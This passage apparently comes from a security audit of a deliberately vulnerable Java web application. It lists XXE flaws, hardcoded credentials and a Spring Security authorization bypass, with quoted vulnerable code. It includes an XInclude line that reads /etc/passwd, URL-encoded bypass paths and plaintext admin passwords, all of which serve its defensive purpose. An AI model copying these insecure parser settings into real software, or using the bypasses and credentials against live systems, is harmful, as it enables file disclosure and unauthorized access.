- **CWE**: CWE-611
- **Evidence**:
```
            SAXReader reader = new SAXReader();
            // org.dom4j.Document document
            reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j `SAXReader` parses attacker-controlled XML without secure XML processing features. An attacker can submit XML containing external entity definitions to force the parser to access local files or remote URLs, enabling file disclosure, SSRF, and denial of service.

### [HIGH] XML External Entity (XXE) in SAXParser endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:168`
- **CWE**: CWE-611
- **Evidence**:
```
            SAXParserFactory spf = SAXParserFactory.newInstance();
            SAXParser parser = spf.newSAXParser();
            parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: The endpoint creates a default `SAXParserFactory` and parses attacker-controlled XML without disabling DOCTYPE declarations or external entity resolution. This allows an attacker to use external entities to read local files, access internal network resources, or exhaust resources via entity expansion.

### [HIGH] XML External Entity (XXE) in Digester endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:205`
- **CWE**: CWE-611
- **Evidence**:
```
            Digester digester = new Digester();
            digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Apache Commons Digester parses attacker-controlled XML without disabling DOCTYPE declarations or external entity processing. An attacker can embed external entities in the XML payload to trigger file disclosure, SSRF, or denial of service.

### [CRITICAL] XML External Entity (XXE) with reflected output in DocumentBuilder endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:242`
- **CWE**: CWE-611
- **Evidence**:
```
            DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
            DocumentBuilder db = dbf.newDocumentBuilder();
            InputSource is = new InputSource(request.getInputStream());
            Document document = db.parse(is);  // parse xml

            // 遍历xml节点name和value
            StringBuilder buf = new StringBuilder();
            NodeList rootNodeList = document.getChildNodes();
            for (int i = 0; i < rootNodeList.getLength(); i++) {
                Node rootNode = rootNodeList.item(i);
                NodeList child = rootNode.getChildNodes();
                for (int j = 0; j < child.getLength(); j++) {
                    Node node = child.item(j);
                    buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
                }
            }
            return buf.toString();
```
- **Explanation**: The endpoint parses attacker-controlled XML with a default `DocumentBuilder` and then returns parsed node text in the HTTP response. If an attacker defines an external entity pointing to a local file or internal URL and references it in the XML document, the resolved content can be reflected directly in the response, enabling direct arbitrary file disclosure and SSRF.

### [HIGH] XML External Entity / XInclude file inclusion in DocumentBuilder endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:298`
- **CWE**: CWE-611
- **Evidence**:
```
            DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
            dbf.setXIncludeAware(true);   // 支持XInclude
            dbf.setNamespaceAware(true);  // 支持XInclude
            DocumentBuilder db = dbf.newDocumentBuilder();
            StringReader sr = new StringReader(body);
            InputSource is = new InputSource(sr);
            Document document = db.parse(is);  // parse xml

            NodeList rootNodeList = document.getChildNodes();
            response(rootNodeList);
```
- **Explanation**: The endpoint enables XInclude processing and parses attacker-controlled XML without disabling external entity resolution. An attacker can use XInclude elements such as `<xi:include href="file:///etc/passwd"/>` or remote URLs to cause the parser to include external content. The included content is passed to `response()`, which logs node values, enabling file disclosure through logs and SSRF.

### [HIGH] XML External Entity (XXE) in XMLReader endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:351`
- **CWE**: CWE-611
- **Evidence**:
```
            SAXParserFactory spf = SAXParserFactory.newInstance();
            SAXParser saxParser = spf.newSAXParser();
            XMLReader xmlReader = saxParser.getXMLReader();
            xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The endpoint obtains an `XMLReader` from a default `SAXParser` and parses attacker-controlled XML without disabling DOCTYPE declarations or external entity processing. This allows external entity attacks that can read local files, perform SSRF, or cause denial of service.

### [HIGH] XML External Entity (XXE) via DocumentHelper.parseText
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```
            String body = WebUtils.getRequestBody(req);
            DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` parses attacker-controlled XML without explicit secure XML processing configuration. On vulnerable dom4j versions, or when entity processing is not disabled, an attacker can supply XML with external entities to trigger file disclosure, SSRF, or denial of service. The code comment itself indicates that older dom4j versions are vulnerable unless ENTITY processing is disabled.

### [CRITICAL] XML External Entity (XXE) via Spring Data XMLBeam projection
- **File**: `src/main/java/org/joychou/controller/XXE.java:420`
- **CWE**: CWE-611
- **Evidence**:
```
        @PostMapping(value = "/xmlbeam/vuln")
        HttpEntity<String> post(@RequestBody UserPayload user) {
            try {
                logger.info(user.toString());
                return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
            }catch (Exception e){
                e.printStackTrace();
                return ResponseEntity.ok("error");
            }
        }

        /**
         * The projection interface using XPath and JSON Path expression to selectively pick elements from the payload.
         */
        @ProjectedPayload
        public interface UserPayload {
            @XBRead("//userName")
            String getUserName();
        }
```
- **Explanation**: The endpoint accepts a `@RequestBody UserPayload` projection backed by XMLBeam and Spring Data projections. XML payloads can be processed by XMLBeam, and the projection reads `//userName`. If XMLBeam is not configured to disable external entity resolution, an attacker can send XML containing an external entity inside the selected node. The resolved entity value can be returned in the HTTP response through `getUserName()`, enabling direct arbitrary file disclosure and SSRF. This corresponds to the known Spring Data REST/XMLBeam XXE issue referenced as CVE-2018-1259.

### [HIGH] Incomplete XInclude mitigation in DocumentBuilder XInclude security endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:328`
- **CWE**: CWE-611
- **Evidence**:
```
            DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();

            dbf.setXIncludeAware(true);   // 支持XInclude
            dbf.setNamespaceAware(true);  // 支持XInclude
            dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
            dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
            dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);

            DocumentBuilder db = dbf.newDocumentBuilder();
            StringReader sr = new StringReader(body);
            InputSource is = new InputSource(sr);
            Document document = db.parse(is);  // parse xml

            NodeList rootNodeList = document.getChildNodes();
            response(rootNodeList);
```
- **Explanation**: Although this endpoint disables DOCTYPE declarations and external general/parameter entities, it still enables XInclude processing. XInclude is not controlled by those DTD-related features, so an attacker can still use XInclude elements to include local files or remote URLs. The included content is passed to `response()` and logged, enabling file disclosure through logs and SSRF.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java



### [HIGH] XML External Entity (XXE) via OOXML parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java`:46
- **CWE**: CWE-611
- **Evidence**:
```
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The controller parses an untrusted uploaded OOXML file directly with `XSSFWorkbook`. In vulnerable Apache POI versions (notably POI-ooxml 3.10 or below, as noted in the code comments), OOXML XML parts can contain malicious XML external entity declarations. An attacker can upload a crafted `.xlsx` file containing external entities and cause the server to resolve them, leading to arbitrary local file disclosure, server-side request forgery (SSRF), and/or denial of service.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java



### [HIGH] XML External Entity (XXE) via xlsx-streamer
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```
StreamingReader.builder().open(file.getInputStream());
```
- **Explanation**: The application parses an uploaded `.xlsx` file using `xlsx-streamer` without ensuring the underlying XML parser is hardened against external entity processing. An attacker can upload a malicious XLSX archive containing crafted XML such as `xl/workbook.xml` with external entity definitions. During parsing, the server may resolve external entities, leading to local file disclosure, SSRF against internal services, or other XML-based attacks.

## src/main/java/org/joychou/security/WebSecurityConfig.java



### [CRITICAL] Hardcoded credentials in in-memory authentication
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:112`
- **CWE**: CWE-798
- **Evidence**:
```
                .inMemoryAuthentication()
                .withUser("joychou").password("joychou123").roles("USER").and()
                .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Valid application accounts and passwords are embedded directly in source code. If this configuration is deployed, an attacker who obtains the source code, decompiled artifact, or otherwise discovers these values can authenticate directly as `admin`, gaining access to protected functionality and potentially administrative control. The passwords are also weak, increasing the likelihood of credential reuse or brute-force success.

### [HIGH] Authorization bypass via RegexRequestMatcher (CVE-2022-22978)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-284
- **Evidence**:
```
                .regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: On affected Spring Security versions, `RegexRequestMatcher` matches the raw request URI before full decoding/normalization. A deny rule such as `/black_path.*` can be bypassed by requesting a URL-encoded or normalized variant, for example `/%2fblack_path` or `//black_path`. The regex may not match the raw URI, while the servlet container or Spring MVC may still route the request to `/black_path`, allowing an attacker to bypass the intended `denyAll()` authorization control and access forbidden endpoints.

### [MEDIUM] Insecure default remember-me key
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:86`
- **CWE**: CWE-321
- **Evidence**:
```
                .rememberMe();
```
- **Explanation**: The remember-me configuration does not specify a cryptographic key. In affected Spring Security versions, the default remember-me key is a known value (`hello`). Token-based remember-me cookies are signed using this key, so an attacker who knows the key and a valid user credential can forge a persistent remember-me cookie and bypass login. The risk is increased here because valid credentials are also hardcoded in the same configuration.

## src/main/resources/logback-online.xml



### [MEDIUM] Insecure Logging Configuration
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-16
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: The Logback `<jmxConfigurator/>` element registers a logging-control MBean with the JVM’s platform MBeanServer. If JMX access is reachable by an attacker, they can change logger levels at runtime, potentially enabling DEBUG/TRACE logging to expose sensitive data, disabling logging to hide activity, or causing excessive log output for denial of service. This is an insecure configuration because logging control is exposed without any shown JMX authentication, authorization, or network restrictions.
